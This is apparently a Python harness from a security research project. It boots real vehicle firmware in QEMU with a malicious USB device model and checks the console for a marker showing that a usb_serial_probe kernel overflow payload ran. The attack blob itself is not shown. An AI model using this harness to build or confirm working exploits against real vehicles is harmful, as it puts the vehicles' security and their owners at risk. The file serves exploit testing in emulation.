#!/usr/bin/env python3
"""Boot the NAC lane with the malicious-USB device attached and watch for
the usb_serial_probe overflow marker (T-EXPLOIT-1 runtime lane).

Boots the real firmware rootfs (snapshot=on) with
`-device usb-nac-overflow,blob=<file>` on the chipidea bus, gets the stock
initramfs shell, insmods the *shipped* usbserial/pl2303 modules, and greps
the serial console for the marker emitted by the blob's UMH payload
(`NAC_USB_OVERFLOW_RAN`).

QEMU must be a build that includes the device model (see
emulator-rt/qemu-usb-overflow/README.md). vehicle_tested=false,
installable=false; QEMU runs snapshot=on only; nothing is written to the
firmware image.
"""
import argparse
import os
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
IMG = ROOT / 'firmware' / 'w4-44.07.33.32' / 'emulator' / 'images'
KVER = '3.10.53.270d5480c20d4e6177e8a5b65b6e92b5d05fb7b5-rt56'
MODDIR = f'/lib/modules/{KVER}/kernel/drivers/usb/serial'
MARKER = b'NAC_USB_OVERFLOW_RAN'


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--blob', required=True, help='blob file from tools/gen_usb_overflow_blob.py')
    ap.add_argument('--qemu', default=os.environ.get('NAC_QEMU') or 'qemu-system-arm')
    ap.add_argument('--speed', default='high', choices=('high', 'full'),
                    help='bus speed (chipidea ports are HS-only)')
    ap.add_argument('--bus', default='usb-bus.3',
                    help='chipidea bus to attach to (try 0/1/2 if 3 fails)')
    ap.add_argument('--log', default='/tmp/nac-usb-overflow.log')
    ap.add_argument('--boot-timeout', type=float, default=420)
    ap.add_argument('--marker-timeout', type=float, default=120)
    args = ap.parse_args()

    blob = str(Path(args.blob).resolve())
    cmd = [
        args.qemu, '-M', 'sabrelite', '-accel', 'tcg,thread=multi',
        '-smp', os.environ.get('NAC_RT_SMP', '4'), '-m', '1G',
        '-device', 'loader,addr=0x02098000,data=0x349,data-len=4',
        '-display', 'none', '-monitor', 'none', '-nic', 'none',
        '-kernel', str(IMG / 'zImage'),
        '-dtb', str(IMG / 'board-headless.dtb'),
        '-initrd', str(IMG / 'earlyaudio-dynamic-emmc.cpio'),
        '-append', 'console=ttymxc0,115200 ignore_loglevel clk_ignore_unused '
                   'nowatchdog root=/dev/mmcblk3 rootwait init=/bin/sh',
        '-drive', f'file={IMG}/rootfs-sd.img,if=none,id=nacroot,format=raw,snapshot=on',
        '-device', 'sd-card,drive=nacroot,bus=sd-bus',
        '-device', f'usb-nac-overflow,blob={blob},speed={args.speed},bus={args.bus}',
        '-serial', 'stdio',
    ]
    logf = open(args.log, 'wb')
    print(f'USB-OVERFLOW-RUN qemu={args.qemu} bus={args.bus} blob={blob}', flush=True)
    p = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=logf,
                         stderr=subprocess.STDOUT)

    def log():
        try:
            return open(args.log, 'rb').read()
        except FileNotFoundError:
            return b''

    def send(s, delay=0.05):
        for ch in s:
            try:
                p.stdin.write(ch.encode())
                p.stdin.flush()
            except BrokenPipeError:
                return
            time.sleep(delay)
        time.sleep(0.5)

    try:
        t0 = time.time()
        booted = False
        while time.time() - t0 < args.boot_timeout:
            data = log()
            if b'/ #' in data[-4000:] or b'# ' in data[-2000:]:
                booted = True
                break
            if p.poll() is not None:
                print(f'USB-OVERFLOW-RUN qemu exited early rc={p.returncode}', flush=True)
                return 1
            time.sleep(2)
        if not booted:
            print('USB-OVERFLOW-RUN boot TIMEOUT', flush=True)
            return 2
        print('USB-OVERFLOW-RUN shell prompt reached; insmodding shipped modules', flush=True)
        send(f'insmod {MODDIR}/usbserial.ko && echo NAC_USB_USBSERIAL_LOADED\n')
        send(f'insmod {MODDIR}/pl2303.ko && echo NAC_USB_PL2303_LOADED\n')
        t0 = time.time()
        while time.time() - t0 < args.marker_timeout:
            data = log()
            if MARKER in data:
                print('USB-OVERFLOW-RAN marker observed on /dev/console', flush=True)
                return 0
            if b'NAC_USB_USBSERIAL_LOADED' not in data and time.time() - t0 > 30:
                print('USB-OVERFLOW-RUN usbserial.ko failed to load', flush=True)
                break
            time.sleep(2)
        print('USB-OVERFLOW-RUN marker NOT observed (see log for probe lines)', flush=True)
        return 3
    finally:
        try:
            p.terminate()
            p.wait(timeout=10)
        except Exception:
            p.kill()
        logf.close()


if __name__ == '__main__':
    sys.exit(main())
